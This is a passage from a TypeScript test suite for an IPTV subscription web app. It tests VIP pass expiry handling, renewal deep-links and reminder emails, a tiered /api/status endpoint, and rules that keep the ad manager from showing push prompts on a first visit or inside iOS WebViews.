        replaceState: (_s: any, _t: string, nextUrl: string) => {
          replacedUrls.push(nextUrl);
          currentHref = `https://mrstv.example${nextUrl}`;
        },
      },
      dispatchEvent: (ev: any) => {
        dispatchedEvents.push(ev?.type || 'unknown');
        return true;
      },
      MRS_ADS: {
        enterVipMode: async (exp: string, opts: any) => {
          enterVipCalls.push({ exp, opts });
        },
      },
    };

    stripVipDeepLinkFromUrl();
    assert.equal(replacedUrls[0], '/');

    const futureIso = new Date(Date.now() + 86_400_000 * 30).toISOString();
    await finalizeVipActivationReload(futureIso, { noReload: true });
    assert.equal(reloadCount, 0);
    assert.ok(dispatchedEvents.includes('shahintv_adfree_updated'));
    assert.equal(enterVipCalls[0]?.opts?.noReload, true);

    await finalizeVipActivationReload(futureIso);
    assert.equal(reloadCount, 1);

    // refreshEntitlement clearing state cleanly and forwarding expiry metadata on 410
    lsMap.set(
      'mrs_vip_entitlement',
      JSON.stringify({
        plan: '1m',
        planLabel: '1 Month',
        expiresAt: futureIso,
        token: okActData.token,
      })
    );
    lsMap.set('mrs_device_id', 'test_device_alpha_001');
    (globalThis as any).fetch = async () => ({
      ok: false,
      status: 410,
      headers: new Headers(),
      json: async () => ({
        ok: false,
        error: {
          code: 'expired',
          friendlyCode: 'EXPIRED',
          message: 'VIP pass expired',
          expiredAt: pastIso,
          plan: '1m',
          planLabel: '1 Month',
          deviceLimit: 2,
          devicesCount: 1,
        },
      }),
    });
    const refRes = await refreshEntitlement();
    assert.equal(refRes.active, false);
    assert.equal(refRes.reason, 'expired');
    assert.equal(refRes.expiredAt, pastIso);
    assert.equal(refRes.plan, '1m');
    assert.equal(refRes.planLabel, '1 Month');
    assert.equal(refRes.deviceLimit, 2);
    assert.equal(refRes.devicesCount, 1);
    assert.equal(lsMap.has('mrs_vip_entitlement'), false);

    // 4. Verify PremiumModal, App, AccountSupportModal, and paymentRouter wiring
    const routerSrc = fs.readFileSync(path.join(process.cwd(), 'server/paymentRouter.ts'), 'utf8');
    const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');
    const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
    const accountSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AccountSupportModal.tsx'), 'utf8');

    assert.ok(routerSrc.includes('formatApiError'));
    assert.ok(routerSrc.includes("res.set('Retry-After'"));
    assert.ok(premiumSrc.includes('initialEmail?: string'));
    assert.ok(premiumSrc.includes('onOpenAccountDevices?: () => void'));
    assert.ok(premiumSrc.includes('Manage Linked Devices'));
    assert.ok(premiumSrc.includes('noReload: true'));
    assert.ok(appSrc.includes('stripVipDeepLinkFromUrl'));
    assert.ok(appSrc.includes('window.location.pathname'));
    assert.ok(appSrc.includes('initialEmail={premiumInitialEmail}'));
    assert.ok(accountSrc.includes('refreshEntitlement'));
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()));
    if (prevFetch === undefined) delete (globalThis as any).fetch;
    else (globalThis as any).fetch = prevFetch;
    if (prevLs === undefined) delete (globalThis as any).localStorage;
    else (globalThis as any).localStorage = prevLs;
    if (prevSs === undefined) delete (globalThis as any).sessionStorage;
    else (globalThis as any).sessionStorage = prevSs;
    if (prevWin === undefined) delete (globalThis as any).window;
    else (globalThis as any).window = prevWin;
  }
});

test('61. 1-click renewal deep-links, expiry reminder queuing, guided device-slot upsell & zero-interruption switch conversion', async () => {
  const { all } = await import('../server/mrs-iptv-backend/src/db.js');
  const {
    buildVipRedeemDeepLink,
    buildVipSupportWhatsAppLink,
    renderActivationEmail,
    renderAutoActivatedEmail,
    renderExpiryReminderEmail,
    queueExpiryReminderEmails,
  } = await import('../server/mrs-iptv-backend/src/mailer.js');
  const { parseVipDeepLink } = await import('../src/lib/codes.ts');

  // 1. 1-Click Deep-Link & WhatsApp Support URL Builders
  const deepUrl = buildVipRedeemDeepLink({
    siteUrl: 'https://mrstv.app/',
    code: 'MRS-1M-AB23-CD45-EF67',
    email: 'subscriber@example.com',
    tab: 'redeem',
  });
  const parsedObj = new URL(deepUrl);
  assert.deepEqual(parseVipDeepLink(parsedObj.search, parsedObj.hash, parsedObj.pathname), {
    shouldOpen: true,
    tab: 'redeem',
    code: 'MRS-1M-AB23-CD45-EF67',
    email: 'subscriber@example.com',
  });

  const waUrl = buildVipSupportWhatsAppLink({
    whatsapp: '+8801810853282',
    orderId: 'ORD-2026-991',
    planLabel: '6 Months',
    email: 'subscriber@example.com',
  });
  assert.ok(waUrl.startsWith('https://wa.me/8801810853282?text='));
  assert.ok(decodeURIComponent(waUrl).includes('ORD-2026-991'));
  assert.ok(decodeURIComponent(waUrl).includes('subscriber@example.com'));

  // 2. Email templates include pre-filled 1-click redeem/renewal deep-links & WhatsApp links
  const actMail = renderActivationEmail({
    order: {
      public_id: 'ORD-DEEP-1',
      plan: '1m',
      email: 'vip-user@example.com',
      customer_name: 'Riyad',
    },
    code: 'MRS-1M-AB23-CD45-EF67',
  });
  assert.ok(actMail.html.includes('vipTab=redeem'));
  assert.ok(actMail.html.includes('MRS-1M-AB23-CD45-EF67'));
  assert.ok(actMail.text.includes('vip-user%40example.com'));
  assert.ok(actMail.html.includes('https://wa.me/'));

  const autoMail = renderAutoActivatedEmail({
    order: {
      public_id: 'ORD-DEEP-2',
      plan: '6m',
      email: 'vip-user@example.com',
    },
    code: 'MRS-6M-AB23-CD45-EF67',
    expiresAt: new Date(Date.now() + 180 * 86_400_000).toISOString(),
  });
  assert.ok(autoMail.html.includes('vipTab=redeem'));
  assert.ok(autoMail.html.includes('MRS-6M-AB23-CD45-EF67'));

  // 3. Expiry reminder email template + idempotent SQLite queueExpiryReminderEmails(24)
  const soonIso = new Date(Date.now() + 6 * 3600_000).toISOString();
  const remMail = renderExpiryReminderEmail({
    entitlement: { plan: '1m', ends_at: soonIso },
    email: 'renew-me@example.com',
    code: 'MRS-1M-CD34-EF56-GH78',
  });
  assert.ok(remMail.html.includes('vipTab=packages'));
  assert.ok(remMail.html.includes('months=6'));
  assert.ok(remMail.html.includes('renew-me%40example.com'));

  const userId = 'usr_expiry_test_61';
  const nowStr = new Date().toISOString();
  run(
    `INSERT OR IGNORE INTO users(id, email, role, status, created_at) VALUES (?, ?, 'customer', 'active', ?)`,
    userId,
    'expiring61@example.com',
    nowStr
  );
  run(
    `INSERT INTO entitlements(user_id, order_id, code_id, plan, active, device_limit, starts_at, ends_at, created_at)
     VALUES (?, NULL, NULL, '1m', 1, 2, ?, ?, ?)`,
    userId,
    nowStr,
    soonIso,
    nowStr
  );

  const firstQueued = queueExpiryReminderEmails(24);
  assert.ok(firstQueued >= 1);
  const secondQueued = queueExpiryReminderEmails(24);
  assert.equal(secondQueued, 0);

  const outboxRows = all(
    `SELECT * FROM email_outbox WHERE mail_kind='expiry_reminder' AND to_email=?`,
    'expiring61@example.com'
  );
  assert.equal(outboxRows.length, 1);
  assert.ok(String(outboxRows[0].html_body).includes('expiring61%40example.com'));

  // 4. Verify verify.js, PremiumModal, AccountSupportModal, and App wiring
  const verifySrc = fs.readFileSync(path.join(process.cwd(), 'server/mrs-iptv-backend/src/verify.js'), 'utf8');
  const premiumSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/PremiumModal.tsx'), 'utf8');
  const accountSrc = fs.readFileSync(path.join(process.cwd(), 'src/components/AccountSupportModal.tsx'), 'utf8');
  const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');

  assert.ok(verifySrc.includes('queueExpiryReminderEmails'));
  assert.ok(premiumSrc.includes('setEmail((prev) => prev || cleanInitialEmail)'));
  assert.ok(premiumSrc.includes('Upgrade 6M VIP · Save 50 TK'));
  assert.ok(premiumSrc.includes('waContextLines'));
  assert.ok(accountSrc.includes('data-device-limit-upsell="1"'));
  assert.ok(accountSrc.includes('Extend 6M · Save 50 TK'));
  assert.ok(accountSrc.includes("onOpenPremiumModal('packages', 6)"));
  assert.ok(appSrc.includes('data-reward-switch-offer="1"'));
  assert.ok(appSrc.includes('rewardSwitchPromptShownRef'));
});

test('62. GET /api/status 4-tier contract, iOS WebView suppression, 2nd-visit push guard, and showGate/showReward wiring', async () => {
  const { signToken, hashDevice, getDhakaDayWindow } = await import('../server/mrs-iptv-backend/src/redeem.js');

  // 1. Anonymous /api/status returns 401 with tier: "none" and expiresAt: null
  const anonRes = await fetch(`${baseUrl}/api/status`);
  assert.equal(anonRes.status, 401);
  const anonJson = (await anonRes.json()) as any;
  assert.equal(anonJson.ok, false);
  assert.equal(anonJson.tier, 'none');
  assert.equal(anonJson.expiresAt, null);
  assert.equal(anonJson.data.active, false);
  assert.equal(anonJson.data.tier, 'none');
  assert.equal(anonJson.data.expiresAt, null);

  // 2. Daily token on /api/status returns 200 with tier: "daily", plan: "daily", active: false, and valid expiresAt
  const dailyDev = 'daily-status-dev-62';
  const dailyDevHash = hashDevice(dailyDev);
  const win = getDhakaDayWindow(4, Date.now());
  const nowMs = Date.now();
  run(
    `INSERT INTO daily_passes(device_hash, ip_hash, day, ads_done, started_at, stage1_at, pass_expires_at, updated_at)
     VALUES (?, 'iphash62', ?, 1, ?, ?, ?, ?)
     ON CONFLICT(device_hash, day) DO UPDATE SET ads_done = 1, pass_expires_at = excluded.pass_expires_at`,
    dailyDevHash,
    win.day,
    nowMs,
    nowMs,
    win.dayEndMs,
    nowMs
  );
  const dailyToken = signToken({
    v: 1,
    kind: 'daily',
    dev: dailyDevHash,
    day: win.day,
    dayEndAt: win.dayEndIso,
    adsDone: 1,
    req: 1,
    exp: Math.floor(win.dayEndMs / 1000),
  });
  const dailyRes = await fetch(`${baseUrl}/api/status?deviceId=${encodeURIComponent(dailyDev)}`, {
    headers: {
      'x-daily-token': dailyToken,
      'x-device-id': dailyDev,
    },
  });
  assert.equal(dailyRes.status, 200);
  const dailyJson = (await dailyRes.json()) as any;
  assert.equal(dailyJson.ok, true);
  assert.equal(dailyJson.tier, 'daily');
  assert.equal(dailyJson.plan, 'daily');
  assert.equal(dailyJson.active, false);
  assert.equal(dailyJson.expiresAt, win.dayEndIso);
  assert.equal(dailyJson.data.tier, 'daily');
  assert.equal(dailyJson.data.expiresAt, win.dayEndIso);

  // 3. ad-manager.js never schedules push prompt on 1st visit and suppresses push/popunder inside iOS WebView
  const runManagerPushProbe = async (opts: {
    prevVisits: number;
    ua: string;
    hasWebkitHandlers?: boolean;
  }) => {
    const storageMap = new Map<string, string>();
    storageMap.set('mrs_ads_visits', String(opts.prevVisits));
    storageMap.set('mrs_ads_consent_v1', 'granted');
    let scheduledTimers = 0;

    const sb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL, Blob,
      setTimeout: (_fn: any, ms: number) => {
        if (ms >= 100 && ms !== 4000) scheduledTimers += 1;
        return 1;
      },
      clearTimeout: () => {},
      setInterval: () => 2,
      clearInterval: () => {},
      Notification: { permission: 'default', requestPermission: async () => 'denied' },
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {},
      dispatchEvent: () => true,
      MRS_AD_STATE: 'free',
      MRS_ADS: { state: () => 'free', tier: () => 'none', _trackLoadedScript: () => {} },
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        testMode: false,
        monetag: { verificationId: 'fa9656182dbc7301dcd9a2326441dcf3', showRegularAds: true, directZones: [] },
        caps: { pushMinVisits: 2, pushDelayMs: 1200 },
      },
      navigator: { language: 'en-US', userAgent: opts.ua },
      location: { pathname: '/', hash: '', search: '' },
      innerWidth: 390,
      webkit: opts.hasWebkitHandlers ? { messageHandlers: { mrsApp: {} } } : undefined,
      localStorage: {
        getItem: (k: string) => (storageMap.has(k) ? storageMap.get(k)! : null),
        setItem: (k: string, v: string) => { storageMap.set(k, String(v)); },
        removeItem: (k: string) => { storageMap.delete(k); },
      },
      sessionStorage: { getItem: () => null, setItem: () => {} },
      document: {
        readyState: 'complete',
        documentElement: { getAttribute: () => null, dataset: {} },
        body: { appendChild: () => {} },
        querySelector: () => null,
        querySelectorAll: () => [],
        getElementById: () => null,
        createElement: (tag: string) => ({
          tagName: tag.toUpperCase(),
          attributes: {},
          style: {},
          setAttribute() {},
          getAttribute() { return null; },
        }),
        addEventListener: () => {},
      },
      fetch: async (url: string) => {
        if (url.includes('/api/ads/config')) {
          return {
            ok: true,
            status: 200,
            json: async () => ({
              ok: true,
              data: {
                formats: { banner: false, sticky: false, popunder: false, interstitial: false, push: true },
                testMode: false,
                monetag: {
                  verificationId: 'fa9656182dbc7301dcd9a2326441dcf3',
                  showRegularAds: true,
                  caps: { pushMinVisits: 2, pushDelayMs: 1200 },
                },
              },
            }),
          };
        }
        return { ok: true, status: 200, json: async () => ({ ok: true }) };
      },
    };
    sb.window = sb;
    vm.runInNewContext(adManagerSource, sb, { filename: 'ad-manager.js' });
    await new Promise((r) => setTimeout(r, 25));
    return scheduledTimers;
  };

  // First visit (prevVisits=0 -> visits=1 < pushMinVisits=2): NEVER schedules push
  const visit1Timers = await runManagerPushProbe({
    prevVisits: 0,
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36',
  });
  assert.equal(visit1Timers, 0);

  // Second visit in normal browser (prevVisits=1 -> visits=2 >= pushMinVisits=2): schedules push pre-prompt
  const visit2Timers = await runManagerPushProbe({
    prevVisits: 1,
    ua: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/130.0.0.0 Safari/537.36',
  });
  assert.equal(visit2Timers, 1);

  // Second visit inside iOS WKWebView (no Safari/ token): blocked by isNativeWebView()
  const iosWebViewTimers = await runManagerPushProbe({
    prevVisits: 2,
    ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148',
  });
  assert.equal(iosWebViewTimers, 0);

  // Second visit with webkit.messageHandlers bridge: blocked by isNativeWebView()
  const iosBridgeTimers = await runManagerPushProbe({
    prevVisits: 2,
    ua: 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
    hasWebkitHandlers: true,
  });
  assert.equal(iosBridgeTimers, 0);

  // 4. App.tsx listens for mrs_open_daily_gate & mrs_open_reward_prompt
  const appSrc = fs.readFileSync(path.join(process.cwd(), 'src/App.tsx'), 'utf8');
  assert.ok(appSrc.includes("addEventListener('mrs_open_daily_gate'"));
  assert.ok(appSrc.includes("addEventListener('mrs_open_reward_prompt'"));
});





